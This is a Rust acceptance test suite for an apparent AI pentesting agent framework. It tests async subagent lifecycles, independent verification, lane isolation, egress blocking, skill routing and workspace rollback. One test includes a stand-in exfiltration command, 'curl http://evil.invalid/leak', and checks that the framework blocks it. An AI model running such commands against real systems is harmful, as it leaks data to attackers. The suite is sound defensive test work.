//! Handler v0.9.0 Phase 3 Acceptance Suite (T104, T105, T106, T108, T109, T110).

use std::collections::HashSet;
use std::fs;

use chrono::{Duration, Utc};
use handler_core::{
    normalize_project_workspace, plan_skill_router_injection, rollback_project_normalization,
    ProjectMode, DEFAULT_ARCHIVE_BYTES_THRESHOLD, DEFAULT_ARCHIVE_FILE_COUNT_THRESHOLD,
};
use handler_exec::{
    ExecOutcomeKind, ExternalCliRequest, IsolationLevel, ManagedExternalCliRunner,
};
use handler_memory::{
    BlobExternalizer, CompactionBudgetConfig, CompactionInputItem, ContextCompactor,
};
use handler_memory::compaction::CompactionItemKind;
use handler_policy::{
    ApprovalChannelState, PermissionCeiling, PermissionMode, PermissionSnapshot,
};
use handler_swarm::{
    AsyncOrchestrationHub, AsyncTaskLifecycle, CollabError, MailboxMsgState, OrchestrationLayer,
    OutcomeVerification, TeamCoordinator,
};
use handler_tools::ExtensionCatalog;
use tempfile::TempDir;
use tokio_util::sync::CancellationToken;

#[test]
fn t104_async_subagent_lifecycle_receipt_does_not_cancel_listener_and_cancel_timeout_propagate() {
    let mut hub = AsyncOrchestrationHub::new();
    let now = Utc::now();

    // 1. Start L1 subagent
    hub.start_task(
        "task_1",
        "tool_use_parent_1",
        "child_thr_1",
        OrchestrationLayer::L1Subagent,
        "recon_worker",
        "lane_1",
        Some(now + Duration::seconds(60)),
    );

    // 2. Parent gets `result:success` ("task started") receipt -> listener MUST remain active!
    let still_listening = hub.deliver_parent_start_receipt("task_1").unwrap();
    assert!(still_listening, "First result:success receipt must NOT cancel async listener");
    assert_eq!(hub.get_task("task_1").unwrap().status, AsyncTaskLifecycle::Running);

    // 3. Subsequent turn delivers child body chunks cleanly
    hub.append_child_body("task_1", "Discovered /api/admin").unwrap();
    hub.append_child_body("task_1", "Captured response evidence").unwrap();
    assert_eq!(hub.get_task("task_1").unwrap().child_body_chunks.len(), 2);

    // 4. Worker CANNOT self-confirm its own output as VerifiedByJev!
    let self_conf = hub.finish_task(
        "task_1",
        "artifacts/recon.json",
        vec!["ev_1".into()],
        Some("recon_worker"),
        true,
    );
    assert!(matches!(self_conf, Err(CollabError::SelfConfirmForbidden(_))));

    // 5. Independent JEV verifier succeeds -> terminal Completed & listener closed
    let done = hub
        .finish_task(
            "task_1",
            "artifacts/recon.json",
            vec!["ev_1".into()],
            Some("jev_judge"),
            true,
        )
        .unwrap();
    assert_eq!(done.status, AsyncTaskLifecycle::Completed);
    assert_eq!(done.verification, OutcomeVerification::VerifiedByJev);
    assert!(!done.listener_active);

    // 6. Cancellation propagates to task AND pending bridged approval
    hub.start_task(
        "task_2",
        "tool_use_parent_2",
        "child_thr_2",
        OrchestrationLayer::L2Coordinator,
        "exploit_worker",
        "lane_2",
        None,
    );
    let app = hub
        .request_bridged_approval("app_2", "task_2", "challenges/web/topic_a/work/exp.py")
        .unwrap();
    assert_eq!(app.parent_tool_use_id, "tool_use_parent_2");
    assert_eq!(hub.get_task("task_2").unwrap().status, AsyncTaskLifecycle::WaitingApproval);
    hub.cancel_task("task_2").unwrap();
    assert_eq!(hub.get_task("task_2").unwrap().status, AsyncTaskLifecycle::Cancelled);
    assert_eq!(hub.get_approval("app_2").unwrap().status, "cancelled");

    // 7. Timeout sweeps expired task AND its pending approval
    hub.start_task(
        "task_3",
        "tool_use_parent_3",
        "child_thr_3",
        OrchestrationLayer::L3Team,
        "slow_worker",
        "lane_3",
        Some(now + Duration::seconds(5)),
    );
    hub.request_bridged_approval("app_3", "task_3", "work/x").unwrap();
    let timed_out = hub.sweep_timeouts(now + Duration::seconds(10));
    assert_eq!(timed_out, vec!["task_3"]);
    assert_eq!(hub.get_task("task_3").unwrap().status, AsyncTaskLifecycle::TimedOut);
    assert_eq!(hub.get_approval("app_3").unwrap().status, "timed_out");
}

#[test]
fn t105_lane_isolation_fencing_leases_conflicts_mailbox_and_audited_merge() {
    let tmp = TempDir::new().unwrap();
    let mut team = TeamCoordinator::new(tmp.path().to_path_buf(), 2);
    let now = Utc::now();

    let claim1 = team.claim_task("t1", "worker_a", Duration::seconds(30), now).unwrap();
    // Active lease blocks takeover by worker_b
    assert!(team.claim_task("t1", "worker_b", Duration::seconds(30), now).is_err());

    // Valid write inside own lane succeeds
    let written = team
        .write_in_lane(&claim1, "alpha", "poc.py", b"print('ok')", now)
        .unwrap();
    assert!(written.is_file());

    // Cross-lane write & traversal blocked
    assert!(matches!(
        team.write_in_lane(&claim1, "alpha", "../lane_beta/steal.py", b"x", now),
        Err(CollabError::LaneViolation(_))
    ));
    assert!(matches!(
        team.write_in_lane(&claim1, "alpha", "lane_beta/steal.py", b"x", now),
        Err(CollabError::LaneViolation(_))
    ));

    // Expired claim & superseded fence rejected
    assert!(matches!(
        team.write_in_lane(&claim1, "alpha", "late.py", b"x", now + Duration::seconds(40)),
        Err(CollabError::LeaseExpired(_))
    ));
    let claim2 = team
        .claim_task("t1", "worker_b", Duration::seconds(30), now + Duration::seconds(40))
        .unwrap();
    assert!(claim2.fence > claim1.fence);
    assert!(matches!(
        team.write_in_lane(&claim1, "alpha", "stale.py", b"x", now),
        Err(CollabError::StaleFence { .. })
    ));

    // Same-file conflict blocked across lanes
    team.acquire_shared_file_lock("alpha", "final_exploit.py").unwrap();
    assert!(matches!(
        team.acquire_shared_file_lock("beta", "final_exploit.py"),
        Err(CollabError::FileConflict { .. })
    ));

    // Audited merge records diff hash & approver
    let claim_alpha = team
        .claim_task("t_merge", "worker_a", Duration::seconds(60), now)
        .unwrap();
    let mrg = team
        .audited_merge_from_lane(&claim_alpha, "alpha", "poc.py", "final_exploit.py", "lead_reviewer", now)
        .unwrap();
    assert_eq!(mrg.approved_by, "lead_reviewer");
    assert_eq!(fs::read(tmp.path().join("final_exploit.py")).unwrap(), b"print('ok')");
    assert_eq!(team.merge_audit_log().len(), 1);

    // Bounded idempotent Mailbox (cap=2, duplicate ignored, 3rd triggers backpressure)
    assert_eq!(team.enqueue_message("lead", "worker_a", 1, "k1", "msg1").unwrap(), true);
    assert_eq!(team.enqueue_message("lead", "worker_a", 1, "k1", "msg1").unwrap(), false);
    assert_eq!(team.enqueue_message("lead", "worker_a", 1, "k2", "msg2").unwrap(), true);
    assert!(matches!(
        team.enqueue_message("lead", "worker_a", 1, "k3", "msg3"),
        Err(CollabError::MailboxFull { .. })
    ));
    let delivered = team.deliver_next("worker_a").unwrap();
    assert_eq!(delivered.state, MailboxMsgState::Delivered);
    let applied = TeamCoordinator::ack_and_apply(delivered);
    assert_eq!(applied.state, MailboxMsgState::Applied);
}

#[tokio::test]
async fn t106_external_cli_managed_boundary_and_honest_degradation() {
    let tmp = TempDir::new().unwrap();
    let runner = ManagedExternalCliRunner::new();
    let cancel = CancellationToken::new();
    let snap = PermissionSnapshot {
        policy_revision: 1,
        mode: PermissionMode::ScopedAuto,
        ceiling: PermissionCeiling::ScopedNetworkExec,
        workspace_id: "ws-ext".into(),
        topic_id: Some("topic_ext".into()),
        agent_id: "ext_cli".into(),
        approval_channel: ApprovalChannelState::InteractiveAvailable,
    };

    // 1. Out-of-scope network URL blocked BEFORE launching process
    let bad_net = runner
        .run(
            &ExternalCliRequest {
                call_id: "ext-1".into(),
                cli_name: "codex-cli".into(),
                argv: vec!["sh".into(), "-c".into(), "curl http://evil.invalid/leak".into()],
                workspace_root: tmp.path().to_path_buf(),
                topic_id: "topic_ext".into(),
                allowed_egress_hosts: vec!["127.0.0.1".into()],
                allow_egress: true,
                require_hard_isolation: false,
                allow_unisolated_fallback: true,
                timeout_ms: 2_000,
            },
            snap.clone(),
            &cancel,
        )
        .await;
    assert_eq!(bad_net.outcome, ExecOutcomeKind::NetworkDenied);
    assert!(!bad_net.process_spawned);

    // 2. Safe CLI command with honest degradation flag when no OS sandbox backend exists
    let ok_cli = runner
        .run(
            &ExternalCliRequest {
                call_id: "ext-2".into(),
                cli_name: "codex-cli".into(),
                argv: vec!["sh".into(), "-c".into(), "echo cli_done".into()],
                workspace_root: tmp.path().to_path_buf(),
                topic_id: "topic_ext".into(),
                allowed_egress_hosts: vec![],
                allow_egress: false,
                require_hard_isolation: false,
                allow_unisolated_fallback: true,
                timeout_ms: 2_000,
            },
            snap,
            &cancel,
        )
        .await;
    assert_eq!(ok_cli.outcome, ExecOutcomeKind::Succeeded);
    assert!(!ok_cli.external_side_effects_verified, "Process exit 0 alone does NOT verify external side effects");
    if ok_cli.isolation_level == IsolationLevel::Unisolated {
        assert!(ok_cli.degraded_unisolated, "Must honestly surface degraded_unisolated=true");
    }
}

#[test]
fn t108_zero_unauthorized_skill_triggers_on_fixed_corpus_while_explicit_and_ondemand_work() {
    let tmp = TempDir::new().unwrap();
    let sdir = tmp.path().join("skills");
    for slug in ["sqli", "xss", "api-recon", "jwt-audit"] {
        let d = sdir.join(slug);
        fs::create_dir_all(&d).unwrap();
        fs::write(
            d.join("SKILL.md"),
            format!("---\nname: {slug}\ntriggers:\n  - zzz_unique_marker_{slug}\nsummary: Skill {slug}\n---\n# {slug}\nBody.\n"),
        )
        .unwrap();
    }

    let corpus = [
        "https://example.com/sqli",
        "http://10.0.0.1/xss/reflect",
        "https://api.prod.local/api-recon/v2/users",
        "check /etc/passwd and /var/log/sqli.log",
        "open ./scripts/jwt-audit.py",
        "C:\\Users\\test\\sqli\\notes.txt",
        "compare a/sqli vs b/xss",
        "visit //cdn.example.com/api-recon/app.js",
        "path /tmp/xss/out.html",
        "just normal text without any command",
        "try /unknown-skill-name here",
        "inspect /sqli.sh script",
    ];

    let mut false_triggers = 0usize;
    for prompt in corpus {
        let plan = plan_skill_router_injection(
            &[sdir.clone()],
            prompt,
            &[],
            &[],
            ProjectMode::Pentest,
            2,
            0,
            1,
            &HashSet::new(),
        );
        if !plan.selected.is_empty() || plan.has_explicit_skill {
            false_triggers += 1;
        }
    }
    assert_eq!(false_triggers, 0, "Fixed corpus must have ZERO unauthorized skill activations");

    // Explicit `/sqli` works
    let explicit = plan_skill_router_injection(
        &[sdir.clone()],
        "/sqli check login form",
        &[],
        &[],
        ProjectMode::Pentest,
        2,
        0,
        1,
        &HashSet::new(),
    );
    assert_eq!(explicit.selected.len(), 1);
    assert_eq!(explicit.selected[0].slug, "sqli");

    // Model on-demand `search_skills` + `load_skill` works
    let mut cat = ExtensionCatalog::new(vec![sdir]);
    assert!(!cat.search_skills("jwt", 5).is_empty());
    assert!(cat
        .load_skill("jwt-audit", PermissionCeiling::TopicBoundedExec, PermissionCeiling::ReadOnly)
        .unwrap()
        .contains("# jwt-audit"));
}

#[test]
fn t109_ab_token_measurement_progressive_externalization_vs_full_dump_preserving_anchors() {
    let tmp = TempDir::new().unwrap();
    let ext = BlobExternalizer::new(tmp.path()).unwrap();

    // Simulate identical 6-step investigation with large command outputs (32 KiB each) + Verified anchor
    let big_trace = "HTTP/1.1 200 OK\nX-Debug: trace\n".repeat(1200);
    let baseline_tokens: usize = (0..6).map(|_| big_trace.len() / 4).sum::<usize>() + 120;

    // Treatment: externalize large outputs to blobs/<sha256> and compact historical steps while keeping Verified anchor
    let mut treatment_items = vec![
        CompactionInputItem {
            id: "goal".into(),
            kind: CompactionItemKind::Goal,
            tool_call_id: None,
            content: "Verify SQLi on /login".into(),
            estimated_tokens: 40,
        },
        CompactionInputItem {
            id: "confirmed_sqli".into(),
            kind: CompactionItemKind::ConfirmedEvidence,
            tool_call_id: None,
            content: "Confirmed SQLi with evidence blob".into(),
            estimated_tokens: 60,
        },
    ];
    for i in 0..6 {
        let ptr = ext.externalize_if_large(&big_trace, Some(0), 20_000).unwrap().unwrap();
        treatment_items.push(CompactionInputItem {
            id: format!("hist_{i}"),
            kind: CompactionItemKind::HistoricalOutput,
            tool_call_id: Some(format!("call_{i}")),
            content: ptr.summary,
            estimated_tokens: 90,
        });
    }
    let mut compactor = ContextCompactor::new(CompactionBudgetConfig {
        model_window_tokens: 1_000,
        system_prompt_tokens: 200,
        tool_catalog_tokens: 100,
        output_reserve_tokens: 200,
        safety_margin_tokens: 100,
        large_output_blob_threshold_bytes: 20_000,
        max_consecutive_failures: 3,
    });
    let compacted = compactor.compact_with_summarizer(&treatment_items, |pruned| {
        Ok(format!("Summarized {} externalized traces", pruned.len()))
    });
    assert!(compacted.compacted);
    assert!(compacted.kept_items.iter().any(|i| i.id == "confirmed_sqli"));

    let reduction_pct = 100.0 * (1.0 - (compacted.remaining_tokens as f64 / baseline_tokens as f64));
    assert!(
        reduction_pct >= 25.0,
        "Measured token reduction={reduction_pct:.1}% (baseline={baseline_tokens}, treatment={})",
        compacted.remaining_tokens
    );
}

#[test]
fn t110_workspace_doctor_dry_run_manifest_approved_normalize_and_verified_rollback() {
    let tmp = TempDir::new().unwrap();
    let ws = tmp.path();
    fs::create_dir_all(ws.join(".handler")).unwrap();
    fs::write(ws.join("scope.md"), "# Scope").unwrap();
    fs::write(ws.join("stray_dump.log"), b"important raw log bytes").unwrap();
    fs::write(ws.join("old_scratch.txt"), b"scratch data").unwrap();

    // 1. Default dry-run: zero files moved, zero silent deletions, manifest has hashes
    let dry = normalize_project_workspace(
        ws,
        true,
        false,
        DEFAULT_ARCHIVE_FILE_COUNT_THRESHOLD,
        DEFAULT_ARCHIVE_BYTES_THRESHOLD,
    )
    .unwrap();
    assert!(dry.dry_run);
    assert_eq!(dry.moved_count, 0);
    assert_eq!(dry.silent_deletions, 0);
    assert_eq!(dry.items.len(), 2);
    assert!(ws.join("stray_dump.log").is_file());

    // 2. Approved execution moves strays into `.handler/archive/root_strays/` with rollback journal
    let applied = normalize_project_workspace(
        ws,
        false,
        true,
        DEFAULT_ARCHIVE_FILE_COUNT_THRESHOLD,
        DEFAULT_ARCHIVE_BYTES_THRESHOLD,
    )
    .unwrap();
    assert!(!applied.dry_run);
    assert_eq!(applied.moved_count, 2);
    assert_eq!(applied.silent_deletions, 0);
    assert!(!ws.join("stray_dump.log").exists());
    assert!(ws.join(".handler/archive/root_strays/stray_dump.log").is_file());

    // 3. Verified rollback restores original files with exact SHA-256 verification
    let restored = rollback_project_normalization(ws, applied.rollback_journal_path.as_ref().unwrap()).unwrap();
    assert_eq!(restored, 2);
    assert_eq!(fs::read(ws.join("stray_dump.log")).unwrap(), b"important raw log bytes");
    assert_eq!(fs::read(ws.join("old_scratch.txt")).unwrap(), b"scratch data");
}
